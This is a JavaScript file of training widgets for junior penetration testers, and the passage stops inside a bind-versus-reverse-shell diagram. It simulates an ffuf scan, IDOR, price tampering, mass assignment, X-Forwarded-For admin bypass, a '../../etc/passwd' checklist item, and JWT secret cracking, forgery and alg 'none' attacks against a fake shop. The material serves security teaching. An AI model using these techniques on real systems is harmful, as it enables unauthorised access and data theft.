/* Junior VAPT widgets: scope checker, directory brute-force reader, CVSS 3.1 calculator, request tamper lab,
   web checklist, JWT decoder/attacks, reverse vs bind shells, Linux privesc terminal, finding builder. */
(() => {
  const W = window.ATLAS.widgets;
  const esc = s => String(s).replace(/[&<>"']/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
  const head = (t, k = 'try it') => `<div class="w-h"><b>${t}</b><span>${k}</span></div>`;
  const ic = s => esc(s).replace(/`([^`]+)`/g, '<code>$1</code>').replace(/\*\*([^*]+)\*\*/g, '<b>$1</b>');
  const copy = (txt, btn) => { const o = btn.textContent; if (navigator.clipboard) navigator.clipboard.writeText(txt).then(() => { btn.textContent = 'Copied ✓'; setTimeout(() => btn.textContent = o, 1400); }, () => { btn.textContent = 'Copy blocked'; }); };

  /* ---- CVSS 3.1 base score (FIRST specification) ---- */
  const CV = { AV: { N: .85, A: .62, L: .55, P: .2 }, AC: { L: .77, H: .44 }, PR: { N: [.85, .85], L: [.62, .68], H: [.27, .5] }, UI: { N: .85, R: .62 }, CIA: { H: .56, L: .22, N: 0 } };
  const roundup = x => { const i = Math.round(x * 100000); return i % 10000 === 0 ? i / 100000 : (Math.floor(i / 10000) + 1) / 10; };
  const cvss31 = m => {
    const ch = m.S === 'C';
    const iss = 1 - (1 - CV.CIA[m.C]) * (1 - CV.CIA[m.I]) * (1 - CV.CIA[m.A]);
    const imp = ch ? 7.52 * (iss - 0.029) - 3.25 * Math.pow(iss - 0.02, 15) : 6.42 * iss;
    const ex = 8.22 * CV.AV[m.AV] * CV.AC[m.AC] * CV.PR[m.PR][ch ? 1 : 0] * CV.UI[m.UI];
    if (imp <= 0) return 0;
    return roundup(Math.min((ch ? 1.08 : 1) * (imp + ex), 10));
  };
  const sevOf = s => s === 0 ? 'None' : s < 4 ? 'Low' : s < 7 ? 'Medium' : s < 9 ? 'High' : 'Critical';
  const SEVC = { None: 'slate', Low: 'teal', Medium: 'amber', High: 'coral', Critical: 'rose' };
  const parseVec = v => { const m = {}; String(v).replace(/^CVSS:3\.[01]\//, '').split('/').forEach(p => { const [k, x] = p.split(':'); if (k && x) m[k] = x; }); return m; };
  const vecOf = m => `CVSS:3.1/AV:${m.AV}/AC:${m.AC}/PR:${m.PR}/UI:${m.UI}/S:${m.S}/C:${m.C}/I:${m.I}/A:${m.A}`;
  const validVec = m => ['AV', 'AC', 'PR', 'UI', 'S', 'C', 'I', 'A'].every(k => m[k]) && CV.AV[m.AV] !== undefined && CV.AC[m.AC] !== undefined && CV.PR[m.PR] && CV.UI[m.UI] !== undefined && /^[UC]$/.test(m.S) && [m.C, m.I, m.A].every(x => CV.CIA[x] !== undefined);
  window.ATLAS.cvss31 = v => { const m = typeof v === 'string' ? parseVec(v) : v; return validVec(m) ? cvss31(m) : null; };

  /* 1. Scope checker */
  W.scope = el => {
    const Q = [
      ['Port scan of api.shop-lab.example on Tuesday at 23:00 IST', 'in', 'Matches *.shop-lab.example, inside the window, scanning is allowed.'],
      ['SQL injection test on pay.shop-lab.example', 'out', 'Explicitly excluded: it is the third-party payment provider. Testing it could be a crime against a company that never agreed.'],
      ['Ten password guesses per account against SSH on 10.20.0.40 at 01:00', 'out', 'Inside scope and window, but the RoE caps password attempts at 5 per account (lockout is at 6). Doing 10 breaks the rules and locks real users out.'],
      ['Nmap scan of 10.20.1.5', 'out', '10.20.0.0/24 covers 10.20.0.0-10.20.0.255 only. 10.20.1.5 is a different subnet.'],
      ['Directory brute force on www.shop-lab.example on Wednesday at 14:00', 'out', 'Right target, wrong time. The testing window is 22:00-06:00. Daytime traffic could hurt real customers.'],
      ['Sending a fake "IT update" email to staff to capture VPN passwords', 'out', 'Social engineering is not allowed in this RoE.'],
      ['staging.shop-lab.example, found on crt.sh, not in the client\'s asset list', 'ask', 'It matches the wildcard, but you are not sure the client owns or runs it (it could be a vendor). Email the client contact and wait for a written yes.'],
      ['A public storage bucket named "shop-lab-backups" that seems to belong to the client', 'ask', 'Not in the listed scope. Report the exposure to your contact immediately and ask before touching it. Never download its data.'],
      ['Running a slowloris attack to check if www survives heavy load', 'out', 'Denial of service is forbidden in this RoE (and almost every RoE without special arrangements).'],
      ['After finding SQL injection on 10.20.0.15, dumping the whole customer table as proof', 'out', 'The target is in scope, but proof must be minimal: DB version, table names or a row count. Pulling all customer data creates a data breach and a DPDP Act problem.']
    ];
    let i = 0, score = 0, locked = false;
    el.classList.add('widget');
    el.innerHTML = `${head('Is this allowed?', 'scope check')}
      <div class="roe"><b>📜 Rules of engagement: Shop-Lab web &amp; network test</b><ul>
      <li><b>In scope:</b> <code>*.shop-lab.example</code>, <code>10.20.0.0/24</code></li>
      <li><b>Out of scope:</b> <code>pay.shop-lab.example</code> (third-party payment provider), anything not listed</li>
      <li><b>Window:</b> Monday-Friday, 22:00-06:00 IST</li>
      <li><b>Not allowed:</b> denial of service, social engineering, more than 5 password attempts per account</li>
      <li><b>Data:</b> prove access with the minimum data; stop and call if you find something critical</li></ul></div>
      <div class="vd-card" id="scQ"></div><div class="w-row" id="scB"><button class="w-btn" data-a="in">✅ Allowed</button><button class="w-btn" data-a="out">⛔ Not allowed</button><button class="w-btn" data-a="ask">❓ Ask the client first</button></div><div class="osi-info" id="scA" hidden></div><div class="w-row"><button class="w-btn on" id="scN" hidden>Next ▶</button><span class="w-small" id="scS"></span></div>`;
    const Qe = el.querySelector('#scQ'), A = el.querySelector('#scA'), N = el.querySelector('#scN'), Sc = el.querySelector('#scS');
    const LBL = { in: 'Allowed', out: 'Not allowed', ask: 'Ask the client first' };
    const show = () => {
      locked = false; A.hidden = true; N.hidden = true; el.querySelectorAll('[data-a]').forEach(b => { b.disabled = false; b.classList.remove('on'); });
      if (i >= Q.length) { Qe.innerHTML = `<b>Score ${score}/${Q.length}.</b> ${score >= 9 ? 'You think like a professional. Clients trust testers like this.' : 'Scope mistakes end careers. Re-read the RoE list and try again.'}`; el.querySelector('#scB').hidden = true; N.hidden = false; N.textContent = 'Start again'; return; }
      el.querySelector('#scB').hidden = false;
      Qe.innerHTML = `<span class="vd-n">Situation ${i + 1} of ${Q.length}</span>${esc(Q[i][0])}`; Sc.textContent = `Score ${score}/${i}`;
    };
    el.querySelectorAll('[data-a]').forEach(b => b.onclick = () => {
      if (locked) return; locked = true; const q = Q[i], ok = b.dataset.a === q[1]; if (ok) score++;
      el.querySelectorAll('[data-a]').forEach(x => { x.disabled = true; if (x.dataset.a === q[1]) x.classList.add('on'); });
      A.hidden = false; A.innerHTML = `${ok ? '✅ Correct.' : `❌ Answer: <b>${LBL[q[1]]}</b>.`} ${esc(q[2])}`;
      i++; N.hidden = false; N.textContent = i >= Q.length ? 'See score' : 'Next ▶'; Sc.textContent = `Score ${score}/${i}`;
    });
    N.onclick = () => { if (i >= Q.length && N.textContent === 'Start again') { i = 0; score = 0; } show(); };
    show();
  };

  /* 2. Directory brute force: read the results */
  W.dirbust = el => {
    const R = [
      ['robots.txt', 200, 68, 'Always read it. "Disallow" lines often list the paths the owner wants hidden: free recon.'],
      ['login', 200, 3412, 'The login page. Note it for authentication tests (lockout, enumeration, default creds if allowed).'],
      ['admin', 302, 0, 'Redirects (302) to /login: an admin panel exists. Test access control: can a normal user reach /admin/* pages directly?'],
      ['uploads', 301, 0, 'A directory (301 adds a trailing slash). Check for directory listing and whether uploaded files run as code.'],
      ['api', 401, 52, '401 = exists but needs authentication. Look for docs at /api/docs, /swagger.json, /openapi.json.'],
      ['server-status', 403, 199, '403 = exists but forbidden. Apache\'s status page. Sometimes reachable via SSRF from localhost later.'],
      ['.git/HEAD', 200, 23, 'An exposed Git repository! Tools like git-dumper can rebuild the full source code and history, often with passwords. High severity.'],
      ['backup.zip', 200, 4405120, 'A 4.2 MB backup anyone can download. Typically contains source code and config files with database passwords. Critical until proven otherwise.'],
      ['phpinfo.php', 200, 81234, 'Information disclosure: PHP version, modules, file paths, sometimes environment variables with secrets.'],
      ['test', 500, 1902, 'Server error: may show a stack trace with framework versions and file paths. Worth a look.']
    ];
    const ST = { 200: ['OK', 'teal'], 301: ['Moved permanently', 'sky'], 302: ['Found (redirect)', 'sky'], 401: ['Unauthorized', 'amber'], 403: ['Forbidden', 'amber'], 500: ['Server error', 'coral'] };
    let t = [];
    el.classList.add('widget');
    el.innerHTML = `${head('Read an ffuf run', 'tap a result')}<div class="term"><div class="term-bar"><i></i><i></i><i></i><span>kali@lab: ~</span></div><div class="term-body"><div class="t-line t-cmd">ffuf -u http://10.10.10.5/FUZZ -w common.txt -mc 200,301,302,401,403,500</div><div id="dbO"></div></div></div><div class="w-row"><button class="w-btn on" id="dbR">▶ Run</button><span class="w-small">404s are hidden by -mc. 4,614 words tried.</span></div><div class="osi-info" id="dbI">Press Run, then tap any result line.</div>`;
    const O = el.querySelector('#dbO'), I = el.querySelector('#dbI');
    const run = () => {
      t.forEach(clearTimeout); t = []; O.innerHTML = '';
      R.forEach((r, k) => t.push(setTimeout(() => {
        const b = document.createElement('button'); b.className = 'db-l'; b.dataset.k = k;
        b.innerHTML = `<span>${esc(r[0].padEnd(16))}</span><span class="db-s c-${ST[r[1]][1]}">[Status: ${r[1]}, Size: ${r[2]}]</span>`;
        b.onclick = () => { O.querySelectorAll('.db-l').forEach(x => x.classList.toggle('on', x === b)); I.innerHTML = `<b>/${esc(r[0])}</b> <span class="chip">${r[1]} ${ST[r[1]][0]}</span><br>${esc(r[3])}`; };
        O.appendChild(b);
      }, k * 220)));
    };
    el.querySelector('#dbR').onclick = run;
  };

  /* 3. CVSS 3.1 calculator */
  W.cvss = el => {
    const M = [
      ['AV', 'Attack vector', [['N', 'Network', 'Over the internet / any network'], ['A', 'Adjacent', 'Same LAN or Wi-Fi only'], ['L', 'Local', 'Needs a session on the machine'], ['P', 'Physical', 'Must touch the device']]],
      ['AC', 'Attack complexity', [['L', 'Low', 'Works every time'], ['H', 'High', 'Needs special conditions or luck']]],
      ['PR', 'Privileges required', [['N', 'None', 'No login needed'], ['L', 'Low', 'A normal user account'], ['H', 'High', 'Admin needed']]],
      ['UI', 'User interaction', [['N', 'None', 'Victim does nothing'], ['R', 'Required', 'Victim must click / open something']]],
      ['S', 'Scope', [['U', 'Unchanged', 'Impact stays in the vulnerable component'], ['C', 'Changed', 'Impact spreads to another component (e.g. XSS hits the user\'s browser)']]],
      ['C', 'Confidentiality', [['H', 'High', 'All data readable'], ['L', 'Low', 'Some data'], ['N', 'None', 'No data']]],
      ['I', 'Integrity', [['H', 'High', 'Can change anything'], ['L', 'Low', 'Can change some things'], ['N', 'None', 'Cannot change data']]],
      ['A', 'Availability', [['H', 'High', 'Can take it down'], ['L', 'Low', 'Slows it down'], ['N', 'None', 'No impact']]]
    ];
    const PRE = [
      ['Unauthenticated SQLi', 'AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H'],
      ['Log4Shell-style RCE', 'AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H'],
      ['IDOR: read others\' orders', 'AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N'],
      ['Stored XSS', 'AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N'],
      ['Reflected XSS', 'AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N'],
      ['Local privilege escalation', 'AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H']
    ];
    let m = parseVec(PRE[0][1]);
    el.classList.add('widget');
    el.innerHTML = `${head('CVSS 3.1 calculator', 'score a finding')}<div class="w-row"><span class="w-small">Presets:</span>${PRE.map((p, i) => `<button class="w-btn" data-p="${i}">${p[0]}</button>`).join('')}</div>
      <div class="cv-grid">${M.map(([k, n, opts]) => `<div class="cv-m"><b>${n} <small>${k}</small></b><div class="cv-o">${opts.map(o => `<button class="w-btn" data-k="${k}" data-v="${o[0]}" title="${esc(o[2])}">${o[1]}</button>`).join('')}</div><small class="cv-h" id="cvh${k}"></small></div>`).join('')}</div>
      <div class="cv-out"><div class="cv-score" id="cvS"></div><div><code id="cvV"></code><div class="w-row"><button class="w-btn" id="cvC">Copy vector</button><input class="w-in" id="cvP" placeholder="or paste a vector: CVSS:3.1/AV:N/…" aria-label="Paste CVSS vector" style="flex:1 1 180px"></div></div></div>`;
    const draw = () => {
      el.querySelectorAll('[data-k]').forEach(b => b.classList.toggle('on', m[b.dataset.k] === b.dataset.v));
      M.forEach(([k, , opts]) => { el.querySelector('#cvh' + k).textContent = (opts.find(o => o[0] === m[k]) || [])[2] || ''; });
      const s = cvss31(m), sv = sevOf(s);
      el.querySelector('#cvS').innerHTML = `<span class="c-${SEVC[sv]}"><b>${s.toFixed(1)}</b><small>${sv}</small></span>`;
      el.querySelector('#cvV').textContent = vecOf(m);
    };
    el.querySelectorAll('[data-k]').forEach(b => b.onclick = () => { m[b.dataset.k] = b.dataset.v; draw(); });
    el.querySelectorAll('[data-p]').forEach(b => b.onclick = () => { m = parseVec(PRE[+b.dataset.p][1]); draw(); });
    el.querySelector('#cvC').onclick = e => copy(vecOf(m), e.target);
    el.querySelector('#cvP').oninput = e => { const x = parseVec(e.target.value.trim()); if (validVec(x)) { m = x; draw(); e.target.classList.remove('bad'); } else e.target.classList.toggle('bad', !!e.target.value.trim()); };
    draw();
  };

  /* 4. Request tamper lab (Burp Repeater style) */
  W.tamper = el => {
    const S = {
      idor: { t: 'IDOR', hint: 'Change the order number in the first line from 1002 to 1001 and press Send.',
        req: 'GET /api/orders/1002 HTTP/1.1\nHost: shop-lab.example\nCookie: session=priya_7f3a9c\nAccept: application/json',
        send: r => { const m = r.match(/^GET\s+\/api\/orders\/(\d+)/m); if (!m) return ['400 Bad Request', '{"error":"malformed request"}', '']; const id = +m[1];
          if (id === 1002) return ['200 OK', '{\n  "order": 1002,\n  "customer": "Priya S",\n  "items": ["Blue kurta"],\n  "address": "12 Lake Road, Coimbatore"\n}', 'Your own order. Now try someone else\'s number.'];
          if (id === 1001 || id === 1003) return ['200 OK', `{\n  "order": ${id},\n  "customer": "${id === 1001 ? 'Rahul M' : 'Anita K'}",\n  "items": ["${id === 1001 ? 'Running shoes' : 'Laptop bag'}"],\n  "address": "${id === 1001 ? '4 Church Street, Bengaluru' : '9 Marine Drive, Kochi'}",\n  "phone": "98xxxxxx${id === 1001 ? '21' : '47'}"\n}`, '🚨 IDOR / BOLA: you are logged in as Priya but received another customer\'s order, address and phone. The server never checked ownership, so every customer\'s personal data is one number away.'];
          return ['404 Not Found', '{"error":"order not found"}', 'That order does not exist. Try 1001.']; } },
      price: { t: 'Price tampering', hint: 'Change price=1499 to price=1 (or qty to -1) in the body and press Send.',
        req: 'POST /cart/checkout HTTP/1.1\nHost: shop-lab.example\nCookie: session=priya_7f3a9c\nContent-Type: application/x-www-form-urlencoded\n\nitem=running-shoes&qty=1&price=1499',
        send: r => { const b = r.split(/\n\s*\n/)[1] || ''; const p = Object.fromEntries(new URLSearchParams(b.trim())); const q = +p.qty, pr = +p.price;
          if (!p.item || isNaN(q) || isNaN(pr)) return ['400 Bad Request', '{"error":"missing item, qty or price"}', ''];
          const total = q * pr;
          return ['200 OK', `{\n  "status": "order placed",\n  "item": "${esc(p.item)}",\n  "qty": ${q},\n  "charged": "₹${total}"\n}`, pr !== 1499 ? `🚨 Business logic flaw: the server trusted the price sent by the browser and charged ₹${total}. The real price lives on the server; it must recalculate the total itself.` : q < 0 ? '🚨 Negative quantity accepted: that is a refund to the attacker.' : q < 1 ? '' : 'Normal purchase. Now change the price or quantity.']; } },
      role: { t: 'Mass assignment', hint: 'Add  "role": "admin"  to the JSON body and press Send.',
        req: 'PUT /api/users/me HTTP/1.1\nHost: shop-lab.example\nCookie: session=priya_7f3a9c\nContent-Type: application/json\n\n{"name": "Priya S", "city": "Coimbatore"}',
        send: r => { const b = (r.split(/\n\s*\n/)[1] || '').trim(); let j; try { j = JSON.parse(b); } catch (e) { return ['400 Bad Request', '{"error":"invalid JSON"}', 'Check your quotes and commas.']; }
          const out = Object.assign({ id: 1002, name: 'Priya S', city: 'Coimbatore', role: 'user' }, j);
          return ['200 OK', JSON.stringify(out, null, 2), out.role !== 'user' ? `🚨 Mass assignment (OWASP API3): the API copied every field you sent into the user record, including role = "${esc(String(out.role))}". You just promoted yourself.` : 'Profile updated normally. What other fields might the user object have?']; } },
      header: { t: 'Header trust', hint: 'Add a new line  X-Forwarded-For: 127.0.0.1  under Host and press Send.',
        req: 'GET /admin/ HTTP/1.1\nHost: shop-lab.example\nCookie: session=priya_7f3a9c',
        send: r => /^x-forwarded-for:\s*127\.0\.0\.1\s*$/im.test(r) ? ['200 OK', '<h1>Admin dashboard</h1>\n<p>Welcome, internal user.</p>', '🚨 Access control bypass: the app only allows /admin from "localhost" and believes the X-Forwarded-For header, which any client can set. Fix: trust that header only from your own proxy.'] : ['403 Forbidden', '<h1>403</h1>\n<p>Admin is only available from the internal network.</p>', 'Blocked by IP. How does the app know your IP? Sometimes from a header…'] }
    };
    let cur = 'idor';
    el.classList.add('widget');
    el.innerHTML = `${head('Repeater: tamper with requests', 'edit and send')}<div class="w-row" id="taT">${Object.entries(S).map(([k, v], j) => `<button class="w-btn ${j ? '' : 'on'}" data-k="${k}">${v.t}</button>`).join('')}</div>
      <div class="rep"><div><b class="w-small">Request (editable)</b><textarea class="rep-req" id="taR" spellcheck="false" aria-label="HTTP request"></textarea><div class="w-row"><button class="w-btn on" id="taS">Send ▶</button><button class="w-btn" id="taH">Hint</button><button class="w-btn" id="taX">Reset</button></div></div>
      <div><b class="w-small">Response</b><pre class="rep-res" id="taO">Press Send.</pre></div></div><div class="osi-info" id="taI">This is a simulation of Burp Repeater against a fake shop. Nothing leaves your browser.</div>`;
    const R = el.querySelector('#taR'), O = el.querySelector('#taO'), I = el.querySelector('#taI');
    const load = () => { R.value = S[cur].req; O.textContent = 'Press Send.'; I.textContent = 'Edit the request, then press Send. Stuck? Press Hint.'; };
    el.querySelectorAll('#taT button').forEach(b => b.onclick = () => { cur = b.dataset.k; el.querySelectorAll('#taT button').forEach(x => x.classList.toggle('on', x === b)); load(); });
    el.querySelector('#taS').onclick = () => { const [st, body, note] = S[cur].send(R.value.replace(/\r/g, '')); O.textContent = `HTTP/1.1 ${st}\n\n${body}`; O.className = 'rep-res ' + (/^2/.test(st) ? 'ok' : 'no'); I.innerHTML = note ? ic(note) : 'Response received.'; };
    el.querySelector('#taH').onclick = () => { I.textContent = '💡 ' + S[cur].hint; };
    el.querySelector('#taX').onclick = load;
    load();
  };

  /* 5. Web pentest checklist (WSTG IDs), saved in this browser */
  W.checklist = el => {
    const KEY = 'ceh-atlas-webcheck';
    const C = [
      ['Recon', [['INFO-02', 'Fingerprint the web server and framework'], ['INFO-03', 'Read robots.txt, sitemap.xml, security.txt'], ['INFO-05', 'Look for secrets in HTML comments and JavaScript'], ['CONF-04', 'Hunt for backups and old files (.bak, .zip, .git)']]],
      ['Configuration', [['CONF-05', 'Find admin interfaces'], ['CONF-06', 'Test HTTP methods (PUT, DELETE, TRACE)'], ['CONF-07', 'Check HSTS and security headers'], ['CRYP-01', 'Check TLS versions and ciphers']]],
      ['Authentication', [['IDNT-04', 'Username enumeration (different errors or timing)'], ['ATHN-03', 'Lockout and rate limiting on login'], ['ATHN-04', 'Bypass login (direct URLs, parameter tricks)'], ['ATHN-09', 'Password reset flow (token reuse, host header)']]],
      ['Authorisation', [['ATHZ-04', 'IDOR: change IDs in URLs and bodies'], ['ATHZ-02', 'Reach admin functions as a normal user'], ['ATHZ-03', 'Escalate role or edit protected fields'], ['ATHZ-01', 'Path traversal (../../etc/passwd)']]],
      ['Sessions', [['SESS-02', 'Cookie flags: Secure, HttpOnly, SameSite'], ['SESS-05', 'CSRF on state-changing actions'], ['SESS-06', 'Logout really kills the session'], ['SESS-03', 'Session fixation']]],
      ['Input handling', [['INPV-01', 'Reflected XSS'], ['INPV-02', 'Stored XSS'], ['INPV-05', 'SQL injection'], ['INPV-12', 'OS command injection'], ['INPV-19', 'SSRF in URL parameters'], ['BUSL-08', 'File upload of unexpected types']]],
      ['Logic & errors', [['BUSL-01', 'Price, quantity and workflow tampering'], ['ERRH-01', 'Verbose errors and stack traces'], ['CLNT-09', 'Clickjacking (X-Frame-Options / CSP)']]]
    ];
    let st = {}; try { st = JSON.parse(localStorage.getItem(KEY)) || {}; } catch (e) {}
    const total = C.reduce((a, c) => a + c[1].length, 0);
    el.classList.add('widget');
    el.innerHTML = `${head('Web pentest checklist (OWASP WSTG)', 'tick as you test')}<div class="w-row"><div class="meter" style="flex:1;min-width:140px"><i id="ckM"></i></div><b class="w-small" id="ckN"></b><button class="w-btn" id="ckR">Clear ticks</button></div><div class="ck">${C.map(([g, items]) => `<fieldset><legend>${g}</legend>${items.map(([id, t]) => `<label><input type="checkbox" data-id="${id}"> <span><code>WSTG-${id}</code> ${esc(t)}</span></label>`).join('')}</fieldset>`).join('')}</div><p class="w-small">Ticks are saved in this browser. Use it on your Juice Shop or DVWA practice runs.</p>`;
    const draw = () => { const n = Object.values(st).filter(Boolean).length; el.querySelector('#ckM').style.cssText = `width:${n / total * 100}%;background:var(--teal)`; el.querySelector('#ckN').textContent = `${n}/${total}`; el.querySelectorAll('[data-id]').forEach(c => c.checked = !!st[c.dataset.id]); };
    el.querySelectorAll('[data-id]').forEach(c => c.onchange = () => { st[c.dataset.id] = c.checked; try { localStorage.setItem(KEY, JSON.stringify(st)); } catch (e) {} draw(); });
    el.querySelector('#ckR').onclick = () => { st = {}; try { localStorage.removeItem(KEY); } catch (e) {} draw(); };
    draw();
  };

  /* 6. JWT decoder + weak-secret crack + forging (all local) */
  W.jwt = el => {
    const enc = new TextEncoder();
    const b64u = s => btoa(unescape(encodeURIComponent(s))).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
    const ub64u = s => decodeURIComponent(escape(atob(s.replace(/-/g, '+').replace(/_/g, '/') + '==='.slice((s.length + 3) % 4))));
    const sign = async (secret, data) => { const k = await crypto.subtle.importKey('raw', enc.encode(secret), { name: 'HMAC', hash: 'SHA-256' }, false, ['sign']); const sig = new Uint8Array(await crypto.subtle.sign('HMAC', k, enc.encode(data))); let bin = ''; sig.forEach(x => bin += String.fromCharCode(x)); return btoa(bin).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, ''); };
    const make = async (h, p, secret) => { const d = b64u(JSON.stringify(h)) + '.' + b64u(JSON.stringify(p)); return d + '.' + (secret === null ? '' : await sign(secret, d)); };
    const SECRET = 'secret123', WORDS = ['password', '123456', 'admin', 'jwtsecret', 'changeme', 'secret', 'qwerty', 'letmein', 'secret123', 'supersecret'];
    let cracked = null;
    el.classList.add('widget');
    el.innerHTML = `${head('JWT decoder and attack lab', 'runs in your browser')}<textarea class="w-in jwt-in" id="jwT" rows="3" spellcheck="false" aria-label="JSON Web Token"></textarea>
      <div class="jwt-parts"><div><b class="w-small">Header</b><pre id="jwH"></pre></div><div><b class="w-small">Payload</b><pre id="jwP"></pre></div></div><div class="w-small" id="jwN"></div>
      <div class="w-row"><button class="w-btn" id="jwK">1. Crack the secret (mini wordlist)</button><button class="w-btn" id="jwF" disabled>2. Forge an admin token</button><button class="w-btn" id="jwZ">Try "alg: none"</button><button class="w-btn on" id="jwS">Send to /api/admin/users</button><button class="w-btn" id="jwX">Reset</button></div><pre class="w-out" id="jwO">The token above is what the shop gave Priya after login. Decode it, then try the attacks.</pre>`;
    const T = el.querySelector('#jwT'), O = el.querySelector('#jwO');
    if (!(window.crypto && crypto.subtle)) { O.textContent = 'Your browser blocks the Web Crypto API on this page (it needs https). Decoding still works.'; }
    const parse = t => { const p = t.trim().split('.'); if (p.length !== 3) throw new Error('A JWT has 3 parts separated by dots.'); return { h: JSON.parse(ub64u(p[0])), p: JSON.parse(ub64u(p[1])), s: p[2], data: p[0] + '.' + p[1] }; };
    const decode = () => {
      try {
        const j = parse(T.value);
        el.querySelector('#jwH').textContent = JSON.stringify(j.h, null, 2); el.querySelector('#jwP').textContent = JSON.stringify(j.p, null, 2);
        const notes = [`Algorithm: <b>${esc(j.h.alg)}</b>${j.h.alg === 'HS256' ? ' (one shared secret signs and verifies: if it is weak, anyone can forge)' : j.h.alg === 'none' ? ' ⚠️ unsigned!' : ''}`];
        if (j.p.exp) notes.push(`Expires: ${new Date(j.p.exp * 1000).toLocaleString()}`);
        if (j.p.role) notes.push(`Role claim: <b>${esc(j.p.role)}</b> (the server trusts this if the signature checks out)`);
        notes.push('Reminder: anyone can read this payload. It is encoded, not encrypted.');
        el.querySelector('#jwN').innerHTML = notes.join(' · ');
        return j;
      } catch (e) { el.querySelector('#jwH').textContent = el.querySelector('#jwP').textContent = ''; el.querySelector('#jwN').textContent = '⚠️ ' + e.message; return null; }
    };
    const server = async t => {
      let j; try { j = parse(t); } catch (e) { return ['401 Unauthorized', 'Malformed token', 'Paste a full token.']; }
      if (j.h.alg === 'none') return ['200 OK (vulnerable library) / 401 (patched)', JSON.stringify({ users: ['priya', 'rahul', 'admin'] }), '🚨 An old or misconfigured JWT library accepted an UNSIGNED token. Modern libraries reject alg "none" unless you force an algorithm list. Fix: always verify with an explicit allow-list like ["HS256"].'];
      if (j.h.alg !== 'HS256') return ['401 Unauthorized', 'unsupported alg', ''];
      if (!(window.crypto && crypto.subtle)) return ['500', 'crypto unavailable', ''];
      if (await sign(SECRET, j.data) !== j.s) return ['401 Unauthorized', 'invalid signature', 'You changed the payload but could not sign it. That is the signature doing its job. Crack the secret first.'];
      if (j.p.exp && j.p.exp * 1000 < Date.now()) return ['401 Unauthorized', 'token expired', ''];
      return j.p.role === 'admin' ? ['200 OK', JSON.stringify({ users: ['priya', 'rahul', 'anita', 'admin'], count: 4 }, null, 2), '🚨 Forged admin token accepted. Root cause: a guessable HMAC secret. Fix: long random secret (32+ bytes) or RS256/ES256 keys, short expiry, rotate keys.'] : ['403 Forbidden', '{"error":"admin role required"}', 'Valid token, but Priya is just a user.'];
    };
    const reset = async () => { cracked = null; el.querySelector('#jwF').disabled = true; const now = Math.floor(Date.now() / 1000); T.value = (window.crypto && crypto.subtle) ? await make({ alg: 'HS256', typ: 'JWT' }, { sub: '1002', name: 'Priya S', role: 'user', iat: now, exp: now + 3600 }, SECRET) : 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMDAyIiwibmFtZSI6IlByaXlhIFMiLCJyb2xlIjoidXNlciJ9.signature-unavailable'; decode(); O.textContent = 'The token above is what the shop gave Priya after login. Decode it, then try the attacks.'; };
    T.oninput = decode;
    el.querySelector('#jwK').onclick = async () => {
      const j = decode(); if (!j || !(window.crypto && crypto.subtle)) return;
      for (let i = 0; i < WORDS.length; i++) { if (await sign(WORDS[i], j.data) === j.s) { cracked = WORDS[i]; O.textContent = `Secret found: "${cracked}" after ${i + 1} guesses.\nReal attackers use hashcat (-m 16500) with millions of guesses per second and big wordlists.`; el.querySelector('#jwF').disabled = false; return; } }
      O.textContent = 'Not in the mini wordlist. (A strong random secret would survive this.)';
    };
    el.querySelector('#jwF').onclick = async () => { const j = decode(); if (!j || !cracked) return; T.value = await make(j.h, Object.assign({}, j.p, { role: 'admin' }), cracked); decode(); O.textContent = 'Payload changed to role "admin" and re-signed with the cracked secret. Now press Send.'; };
    el.querySelector('#jwZ').onclick = async () => { const j = decode() || { p: { sub: '1002', role: 'user' } }; T.value = await make({ alg: 'none', typ: 'JWT' }, Object.assign({}, j.p, { role: 'admin' }), null); decode(); O.textContent = 'Header now says alg "none", role is admin and the signature part is empty. Press Send.'; };
    el.querySelector('#jwS').onclick = async () => { const [st, body, note] = await server(T.value); O.textContent = `GET /api/admin/users → HTTP ${st}\n${body}${note ? '\n\n' + note : ''}`; };
    el.querySelector('#jwX').onclick = reset;
    reset();
  };

  /* 7. Reverse vs bind shell */
  W.shells = el => {
    el.classList.add('widget');
    el.innerHTML = `${head('Bind shell vs reverse shell', 'press play')}<div class="w-row"><button class="w-btn" data-m="bind">▶ Bind shell</button><button class="w-btn" data-m="rev">▶ Reverse shell</button></div>
      <svg viewBox="0 0 600 190" class="nm" role="img" aria-label="Attacker, firewall and victim">
        <line x1="90" y1="95" x2="510" y2="95" stroke="currentColor" stroke-opacity=".25" stroke-width="4" stroke-dasharray="6 6"/>
        <g><rect x="30" y="55" width="120" height="80" rx="12" fill="var(--surface2)" stroke="currentColor" stroke-opacity=".4"/><text x="90" y="88" text-anchor="middle" font-size="24">🐉</text><text x="90" y="112" text-anchor="middle" font-size="13" font-weight="700" fill="currentColor">Pentester (Kali)</text><text x="90" y="127" text-anchor="middle" font-size="10.5" fill="currentColor" opacity=".7">10.10.14.2</text></g>
        <g><rect x="262" y="40" width="76" height="110" rx="10" fill="var(--amber-soft)" stroke="var(--amber)"/><text x="300" y="88" text-anchor="middle" font-size="24">🧱</text><text x="300" y="112" text-anchor="middle" font-size="12" font-weight="700" fill="currentColor">Firewall</text><text x="300" y="127" text-anchor="middle" font-size="9.5" fill="currentColor" opacity=".75">in: deny · out: allow</text></g>
        <g><rect x="450" y="55" width="120" height="80" rx="12" fill="var(--surface2)" stroke="currentColor" stroke-opacity=".4"/><text x="510" y="88" text-anchor="middle" font-size="24">🖥</text><text x="510" y="112" text-anchor="middle" font-size="13" font-weight="700" fill="currentColor">Victim server</text><text x="510" y="127" text-anchor="middle" font-size="10.5" fill="currentColor" opacity=".7">10.10.10.5</text></g>
        <circle class="pkt" id="shP" cx="90" cy="95" r="9" fill="var(--blue)" opacity="0"/>
        <text id="shX" x="300" y="30" text-anchor="middle" font-size="15" font-weight="800" fill="var(--coral)" opacity="0">✖ BLOCKED</text>
